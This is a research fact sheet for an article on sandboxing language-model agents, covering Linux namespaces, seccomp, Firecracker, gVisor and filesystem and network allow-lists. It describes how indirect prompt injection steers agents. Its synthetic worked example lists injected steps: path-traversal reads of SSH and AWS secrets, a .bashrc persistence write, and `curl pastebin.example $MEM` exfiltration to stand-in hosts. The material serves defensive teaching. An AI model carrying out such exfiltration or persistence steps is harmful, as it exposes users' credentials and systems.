# agent-sandboxing — research fact sheet (batch 016)

Catalogue: `agent-sandboxing|智能体沙箱|Agent sandboxing` (agents volume, `src/data/catalogue.txt` line 769).
Researched 2026-12-03 by a Claude research subagent. Fact cutoff 2026-09-04.

## Scope

**This article answers:** when a language-model agent runs commands, reads files and opens network connections, how do we confine *what those actions can reach*, independently of whether the model behaves? It covers: the sandbox as an enforcement boundary outside the model; the threat that motivates it for agents (indirect prompt injection turning retrieved text into actions); OS-level isolation primitives (Linux namespaces, seccomp-bpf filters, chroot/cgroups as listed by Firecracker); stronger boundaries (gVisor's user-space kernel "Sentry", Firecracker microVMs); filesystem + network allow-lists for coding agents (Anthropic's 2025 Claude Code sandbox post); allow-list vs deny-list; path normalisation; why both filesystem and network boundaries are needed; and what a sandbox cannot do.

**Belongs to neighbours (link, do not re-teach):**
- `agent-permissions` — policy decisions per tool call (allow / ask / deny), human approval, approval fatigue, capabilities vs ambient authority, confused deputy. The sandbox article should say "the sandbox bounds what any approved or auto-run action can touch; deciding which calls to run is `agent-permissions`".
- `function-calling` — schema validation, principal from the authenticated session, confirmation flag, idempotency (already published; its limitations section says permission/confirmation is application policy).
- `tool-use` — when a tool call is worth making (Toolformer filtering); already notes side-effecting tools raise permission questions.
- `agent-architectures` — control flow between planner, reactor and world.
- `prompt-injection` (security volume, not yet written) — the attack itself, taxonomies, detection. Here prompt injection is only the motivating threat model.
- `coding-agents`, `computer-use-agents`, `browser-agents` (not yet written) — products that use sandboxes.

## Kind and level

- kind: `engineering`
- level: `intermediate`

## Sources actually read (see data.json sourceChecks for exact locators)

| id | what |
|---|---|
| `linux-namespaces7-man-6-19-scoped-016` | namespaces(7), Linux man-pages 6.19 (page dated 2026-02-08), man7.org HTML; read DESCRIPTION, namespace-type table, "The namespaces API", start of "/proc/pid/ns/". |
| `linux-seccomp2-man-6-19-scoped-016` | seccomp(2), Linux man-pages 6.19 (page dated 2026-06-05), man7.org HTML; read DESCRIPTION (STRICT, FILTER, no_new_privs), "Filters" (seccomp_data, arch check, allow-list advice), filter-return precedence list, NOTES incl. "Caveats", HISTORY. |
| `agache-firecracker-nsdi2020-scoped-016` | Agache et al., "Firecracker: Lightweight Virtualization for Serverless Applications", NSDI '20, pp. 419–424 read (abstract, §1, §1.1, §2, §2.1.1–2.1.3, §3 intro, §3.1–3.3 start, §3.4.1 Jailer). |
| `gvisor-security-model-ffb3b11-scoped-016` | gVisor `g3doc/architecture_guide/security.md` at commit ffb3b11dcf4038d75258363461bb4e84bf80b4a8 (committed 2024-09-22), full file. |
| `anthropic-claude-code-sandboxing-2025-archive-scoped-016` | Anthropic engineering post "Beyond permission prompts: making Claude Code more secure and autonomous", published Oct 20, 2025, by David Dworken and Oliver Weller-Davies; Internet Archive capture 20251026180958, full text. Company self-report. |
| `greshake-indirect-injection-v2-2023-scoped-016` | Greshake et al., arXiv:2302.12173v2 (5 May 2023), read abstract, §1 (pp. 1–2), §2 Fig. 2, §3 and §3.1 (pp. 3–4), Fig. 3, §5.6 Mitigations (p. 12). Shared with agent-permissions. |
| `saltzer-schroeder-protection-1975-scoped-016` | Saltzer & Schroeder, "The Protection of Information in Computer Systems" (1975), U. Virginia CS551 HTML copy; read Section I.A.3 "Design Principles" (eight principles + work factor start). Shared with agent-permissions. |

## Key claims

1. Greshake et al. define *indirect prompt injection*: an adversary places prompts in data likely to be retrieved at inference time, so an LLM-integrated application can be steered without the attacker having a direct interface. [greshake §Abstract, §1 p. 1–2]
2. They argue that once retrieval is added, processing untrusted retrieved data is analogous to executing arbitrary code, blurring data and instructions. [greshake §2 p. 3, text beside Fig. 2]
3. Their Fig. 3 attack chain: attacker plants instructions, the user's query causes retrieval, and if the model has access to APIs/tools these can be used to send data back to the attacker or take unwanted actions. [greshake Fig. 3, §3 p. 3]
4. Injection delivery routes they list: passive (retrieval of web pages, imported code), active (e.g. emails), user-driven (pasted text), hidden (multi-stage, encoded, images). [greshake §3.1 pp. 3–4]
5. Greshake et al. conclude it is "currently hard to imagine a foolproof solution" for adversarial prompting; filtering and supervisor models face evasion and dilemmas. [greshake §5.6 Mitigations p. 12] → motivates enforcing limits *outside* the model.
6. Saltzer & Schroeder's design principles relevant here: fail-safe defaults (base access on permission, default is lack of access), complete mediation (every access to every object checked), least privilege (every program operates with the least set of privileges necessary), economy of mechanism (small, simple protection mechanism). [saltzer §I.A.3 principles a, b, c, f]
7. Their rationale for fail-safe defaults: a mistake in a mechanism that grants explicit permission tends to fail by refusing (noticed quickly); a mistake in an exclusion mechanism tends to fail by allowing access, which may go unnoticed. [saltzer §I.A.3 b]
8. A Linux namespace wraps a global system resource so processes inside it appear to have their own isolated instance; one use is implementing containers. [namespaces(7) DESCRIPTION]
9. The man page lists eight namespace types: Cgroup, IPC, Network, Mount, PID, Time, User, UTS (e.g. Network isolates network devices, stacks, ports; Mount isolates mount points; User isolates user and group IDs). [namespaces(7) "Namespace types" table]
10. Creating namespaces with clone(2)/unshare(2) usually needs CAP_SYS_ADMIN; user namespaces are the exception — since Linux 3.8 no privilege is needed to create one. [namespaces(7) "The namespaces API"]
11. seccomp strict mode permits only read, write, _exit (but not exit_group) and sigreturn(2); other system calls kill the thread (or the process with SIGKILL if single-threaded). [seccomp(2) SECCOMP_SET_MODE_STRICT]
12. seccomp filter mode takes a BPF program that inspects the system call number, architecture, instruction pointer and up to six arguments; filters are inherited by children over fork/clone and preserved across execve. [seccomp(2) SECCOMP_SET_MODE_FILTER; "Filters" struct seccomp_data]
13. Installing a filter requires CAP_SYS_ADMIN in the user namespace or the no_new_privs bit, so an unprivileged process cannot use a malicious filter to subvert a set-user-ID program it then executes. [seccomp(2) SECCOMP_SET_MODE_FILTER]
14. The seccomp page strongly recommends allow-lists over deny-lists: a deny-list must be updated for each newly added dangerous call, and a value's representation can often be changed without changing its meaning, bypassing the deny-list. [seccomp(2) "Filters", paragraph after the arch-check paragraph]
15. When several filters exist, all run and the result is the highest-precedence action returned; order from highest: KILL_PROCESS, KILL_THREAD, TRAP, ERRNO, USER_NOTIF, TRACE, LOG, ALLOW. [seccomp(2) "Filters", paragraph "If multiple filters exist…" and the eight-item list in decreasing precedence; order re-checked against the extracted text.]
16. Caveats: seccomp filters on syscall numbers, but libc wrappers may call differently named syscalls (exit→exit_group, fork→clone; glibc 2.26+ open→openat), and vdso-implemented calls (e.g. clock_gettime) are not seen; filters can also break rarely used legitimate code paths. [seccomp(2) NOTES "Caveats"]
17. Firecracker paper: Linux containers combine cgroups (resource limits), namespaces, seccomp-bpf and chroot; the authors state seccomp-bpf provides the most important security boundary for containers, which forces a security-vs-compatibility trade-off. [firecracker §2.1.1 p. 421]
18. In containers untrusted code calls the host kernel directly (perhaps restricted by seccomp); in virtualization the guest kernel is treated as untrusted and hardware virtualization plus the VMM limit its access to the host (Fig. 1). [firecracker §2.1, Fig. 1, p. 421]
19. Firecracker is a KVM-based VMM in about 50k lines of Rust (96% fewer lines than QEMU); with a minimal guest kernel it reports memory overhead under 5 MB per microVM, boot to application code in under 125 ms, and up to 150 microVMs created per second per host. [firecracker §1 p. 420; §2.1.3 p. 422] (Authors' own measurements/claims.)
20. Firecracker emulates few devices (virtio network and block, serial, partial i8042) and offers block devices instead of filesystem passthrough as a security consideration, because filesystems are large, complex code bases. [firecracker §3.1 pp. 422–423]
21. Defence in depth: the jailer wraps the Firecracker VMM itself in a chroot, pid and network namespaces, dropped privileges and a seccomp-bpf profile that allow-lists 24 syscalls (with argument filtering) and 30 ioctls (22 needed by KVM). [firecracker §3.4.1 p. 424]
22. Design targets from Lambda: up to ~8000 functions to fill 1 TB RAM at 128 MB each; overhead target initially 10% of RAM and CPU, e.g. 102 MB for a 1024 MB function. [firecracker §2 p. 421]
23. gVisor's goal is to minimise the System API attack surface: the Sentry intercepts the application's system calls and implements them itself, and the Sentry's own host system-call surface is minimised; no system call is passed directly through to the host. [gvisor "Goals: Limiting Exposure"; "Principles: Defense-in-Depth" item 1]
24. gVisor's sandbox interacts with the host only via a Gofer connection for files (sandbox in an empty mount namespace), a minimal host syscall set (no new sockets or file opens unless host networking/directfs enabled), and a virtual ethernet device. [gvisor "What can a sandbox do?"]
25. gVisor states it does not protect against hardware side channels and relies on host cgroups for resource exhaustion; network policy must be applied at container level. It also explains that a plain ptrace-based syscall-checking sandbox suffers time-of-check/time-of-use races. [gvisor "System ABI, Side Channels and Other Vectors"; FAQ]
26. Anthropic (Oct 2025) describes Claude Code as permission-based and read-only by default, warns of "approval fatigue", and introduces a sandboxed bash tool built on Linux bubblewrap and macOS seatbelt that enforces filesystem isolation (read/write in the working directory, modification outside blocked) and network isolation (traffic via a proxy that enforces allowed domains and asks the user for new domains), applying also to spawned subprocesses. [anthropic-cc-sandboxing, sections "Keeping users secure", "Sandboxing: a safer…", "Sandboxed bash tool"]
27. The post argues both boundaries are required: without network isolation a compromised agent could exfiltrate files such as SSH keys; without filesystem isolation it could escape the sandbox and gain network access. [anthropic-cc-sandboxing, "Sandboxing: a safer…"]
28. Anthropic reports that in internal usage sandboxing reduced permission prompts by 84% — a company self-report with no method stated. [anthropic-cc-sandboxing, intro paragraph]
29. For the cloud variant, credentials are kept outside the sandbox; a proxy holds the real token and verifies a scoped credential and the git operation (e.g. pushing only to the configured branch). [anthropic-cc-sandboxing, "Claude Code on the web"]

## Equations

Use these three display equations (identical in zh and en).

$$
\mathrm{allow}_{\mathcal{C}}(a)=\mathbb{1}\!\left[\mathrm{op}(a)\in K_{\mathcal{C}}\right]\cdot\mathbb{1}\!\left[\mathrm{norm}(\mathrm{target}(a))\in R_{\mathcal{C}}(\mathrm{op}(a))\right]
$$
- $a$: one requested action (operation + target); $\mathcal{C}$: sandbox configuration; $K_{\mathcal{C}}$: allowed operation kinds; $R_{\mathcal{C}}(o)$: allowed targets for kind $o$ (paths under the workspace, allowed hosts, allowed programs); $\mathrm{norm}$: canonicalisation (resolve `..`, compare whole path components). Default is 0 (fail-safe default).

$$
\mathrm{exfil}_{\mathcal{C}}=\Big(\bigvee_{s\in S}\mathrm{allow}_{\mathcal{C}}(\mathrm{read}\ s)\Big)\wedge\Big(\bigvee_{h\notin H_{\mathcal{C}}}\mathrm{allow}_{\mathcal{C}}(\mathrm{send}\ h)\Big)
$$
- $S$: set of secret files; $H_{\mathcal{C}}$: hosts the user intends to reach. Exfiltration needs *both* a read of some secret and a send to some unintended host; closing either conjunct blocks this attack, closing both is defence in depth.

$$
|\mathcal{A}_{\mathcal{C}}|=\sum_{a\in U}\mathrm{allow}_{\mathcal{C}}(a)
$$
- $U$: the toy universe of (operation, target) pairs; $|\mathcal{A}_{\mathcal{C}}|$ is a crude "reachable surface" count used only inside the toy, not a security metric.

## Worked example (`example.py`, synthetic)

Deterministic, stdlib only (posixpath), no LLM/network/real files. A dict filesystem with 6 files (2 workspace files, a sibling dir `/home/u/project-old/notes.txt`, two secrets `~/.ssh/id_ed25519` and `~/.aws/credentials`, and `~/.bashrc`), 4 hosts (pypi.org, files.pythonhosted.org allowed; attacker.example, pastebin.example not), 4 programs (python, pytest, curl, sh). Hand-written trace: 4 benign steps b1–b4 (read README, write app.py, GET pypi.org, run pytest) then 6 injected steps: i1 read via traversal `/home/u/project/../.ssh/id_ed25519`, i2 read `~/.aws/credentials`, i3 read sibling `project-old`, i4 append to `~/.bashrc`, i5 POST memory to attacker.example, i6 run `curl pastebin.example $MEM` (spawned process — still subject to the network boundary). Universe $|U|=20$ = 6 files × {read, write} + 4 hosts + 4 programs.

Exact output (quote these numbers):

| configuration | benign | injected allowed | surface | leaked | .bashrc |
|---|---|---|---|---|---|
| no sandbox | 4/4 | 6/6 | 20/20 | AWS, SSH | modified |
| deny-list fs (block paths containing ".ssh") | 4/4 | 5/6 | 18/20 | AWS | modified |
| naive prefix fs (`startswith("/home/u/project")`) | 4/4 | 4/6 | 14/20 | SSH | intact |
| fs only (normalised path check) | 4/4 | 2/6 | 12/20 | none | intact |
| net only (pypi hosts) | 4/4 | 4/6 | 18/20 | none | modified |
| fs + net (+ exec allow-list python, pytest, curl) | 4/4 | 0/6 | 9/20 | none | intact |

Per-step rows (Y allowed / n denied) are in example.stdout.txt. Key points the prose should make:
- Deny-list blocked only the `.ssh` read; the AWS secret leaked through i5/i6 (seccomp man page's deny-list warning, transposed to paths).
- Naive prefix check let the traversal string through (normpath gives `/home/u/.ssh/id_ed25519`) and also admitted the sibling `project-old`; it blocked i2 and i4 only.
- fs only: secrets never enter memory, so i5 and i6 succeed but carry nothing secret; still 2/6 injected steps ran.
- net only: both secrets were read and `.bashrc` was modified (a persistence foothold that runs outside the sandbox later), but nothing left the machine. This is the toy version of the "need both" argument in claim 27.
- fs + net: 0/6; i6's curl was an allowed program yet its connection to pastebin.example was refused because the network rule covers spawned processes.
- Benign completion was 4/4 everywhere — in this toy the boundary cost nothing; in real systems over-tight boundaries break legitimate work (seccomp Caveats; Firecracker's security/compatibility trade-off).

## Exercises (with worked answers)

1. **Understanding.** In the toy, "net only" leaks no secret. Why does the article still not call it safe? Give two reasons, one from the toy and one from the Anthropic post.
   *Answer:* In the toy, i4 modified `~/.bashrc` (a write outside the workspace); that file is executed by future shells outside the sandbox, so the attacker gains persistence and later network access. The post states that without filesystem isolation a compromised agent could escape the sandbox and gain network access. Also, secrets were read into agent memory; any later allowed channel (e.g. an allowed host that accepts uploads) could carry them.

2. **Hand calculation.** Configuration "fs + net, exec unrestricted" (normalised fs check, hosts {pypi.org, files.pythonhosted.org}, all 4 programs). (a) Compute $|\mathcal{A}|$. (b) Which injected steps are allowed? (c) Firecracker's initial overhead target was 10%; what is that for a 128 MB function, and how does it compare with the reported <5 MB per microVM?
   *Answer:* (a) workspace files 2 × 2 = 4, hosts 2, programs 4 → 10/20. (b) i1–i4 denied by the fs check; i5 denied (attacker.example not allowed); i6: `curl` is allowed to run but its connection to pastebin.example is denied, and the simulation counts the step as denied → 0/6. (c) 0.10 × 128 MB = 12.8 MB; the reported <5 MB is below that target (authors' own measurement, minimal guest kernel).

3. **Boundary / counterexample.** Change the trace so that the workspace contains `/home/u/project/.env` with an API key, and the injected step uploads memory to `files.pythonhosted.org`. Does "fs + net" stop it? What does this say about sandboxes?
   *Answer:* No. The `.env` read is inside the workspace (allowed) and the upload goes to an allowed host, so both conjuncts of the exfiltration equation are true. A sandbox bounds *where* actions reach, not *whether* an allowed action serves the user. Secrets must be kept out of the sandbox (as in the post's cloud design, where git credentials stay in an outside proxy), and allowed hosts should be narrow (method/path rules) — or the decision moves to the permission layer (`agent-permissions`). Text-only harms (misleading summaries) are not touched at all.

4. **Transfer / method choice.** Pick an isolation mechanism for (a) a hosted service that runs agents' generated code for many unrelated customers on shared machines; (b) a developer laptop where an agent runs tests in the user's repository and must start instantly. Justify from the sources.
   *Answer:* (a) A boundary that does not expose the shared host kernel directly: a microVM (Firecracker: guest kernel untrusted, small VMM, jailer with 24-syscall seccomp profile; <125 ms boot claimed) or a user-space kernel (gVisor: no syscall passed through, minimised host surface). Containers alone rely mainly on seccomp over a shared kernel (Firecracker §2.1.1) and face the security/compatibility trade-off. Neither stops hardware side channels (gVisor FAQ; Firecracker §3.4). (b) OS-level process sandboxing with filesystem + network allow-lists (bubblewrap/seatbelt style, namespaces + seccomp underneath) is cheap and covers subprocesses; add a network proxy with domain allow-list. Accept that one kernel is shared; keep long-lived credentials out of the sandbox.

## Chinese terminology

Checked against existing zh articles: "沙箱" already used in `notebook-practice.mdx` ("超时……并不是沙箱"); "提示注入" is the catalogue name; "主体" used in function-calling; "不可信" common.

| English | 中文 |
|---|---|
| sandbox / sandboxing | 沙箱 / 沙箱隔离 |
| isolation boundary | 隔离边界 |
| indirect prompt injection | 间接提示注入 |
| prompt injection | 提示注入 |
| exfiltration | 数据外泄 |
| persistence (foothold) | 持久化（立足点） |
| allow-list / deny-list | 允许列表 / 拒绝列表 |
| fail-safe defaults | 失败安全默认（默认拒绝） |
| complete mediation | 完全仲裁（每次访问都检查） |
| least privilege | 最小权限 |
| economy of mechanism | 机制经济性 |
| defence in depth | 纵深防御 |
| attack surface | 攻击面 |
| trusted computing base (TCB) | 可信计算基 |
| namespace (Linux) | 命名空间 |
| mount / network / PID / user namespace | 挂载 / 网络 / PID / 用户命名空间 |
| system call | 系统调用 |
| seccomp filter (seccomp-bpf) | seccomp 过滤器 |
| control groups (cgroups) | 控制组（cgroups） |
| virtual machine monitor (VMM) | 虚拟机监视器 |
| microVM | 微虚拟机（microVM） |
| guest kernel / host kernel | 客户机内核 / 宿主机内核 |
| jailer | jailer（监禁器），保留英文 |
| user-space kernel (gVisor Sentry) | 用户态内核（Sentry） |
| side channel | 侧信道 |
| path traversal | 路径穿越 |
| path normalisation / canonicalisation | 路径规范化 |
| proxy (network) | 代理 |
| subprocess | 子进程 |
| approval fatigue | 审批疲劳 |
| credential | 凭据 |

## Pitfalls for the writer

- Do **not** repeat the Anthropic sentence that a successful prompt injection is "fully isolated" as fact; it is the vendor's claim, and exercise 3 shows allowed channels still leak. The 84% prompt reduction is an internal, unmethodised company figure.
- Do not say containers are "insecure" or VMs "secure". Firecracker presents a trade-off; gVisor explicitly says virtualization hardware alone does not make a system more or less secure and that neither approach stops hardware side channels.
- Firecracker numbers (<5 MB, <125 ms, 150/s, ~50k LoC, 24 syscalls/30 ioctls) are the authors' 2020 claims for their configuration; do not present them as current or independently reproduced. We did not read §5 evaluation.
- The seccomp precedence list in claim 15 was checked line by line; KILL_PROCESS and LOG exist since Linux 4.14, USER_NOTIF since 5.0.
- seccomp strict mode: the man page writes "read(2), write(2), _exit(3) (but not exit_group(2)), and sigreturn(2)"; keep the "not exit_group" detail rather than inventing section numbers.
- The toy "surface" count is not a security metric; say so.
- No real sandbox was run; the program is a simulation of decisions, not of OS enforcement. Do not imply namespaces/seccomp were exercised.
- Greshake's paper predates agentic coding tools; it demonstrates attacks on Bing Chat, code completion and synthetic GPT-4 apps — do not claim it attacked coding agents.
- Fact cutoff: the man-pages HTML was *rendered* 2026-09-09 but the page dates (2026-02-08, 2026-06-05) and all features used (Linux 3.5–5.0 era) predate the cutoff. Do not cite anything from those pages that is version-new.
- "Complete mediation" for sandboxes means every action, including those of spawned subprocesses, is checked; the toy shows this with i6.
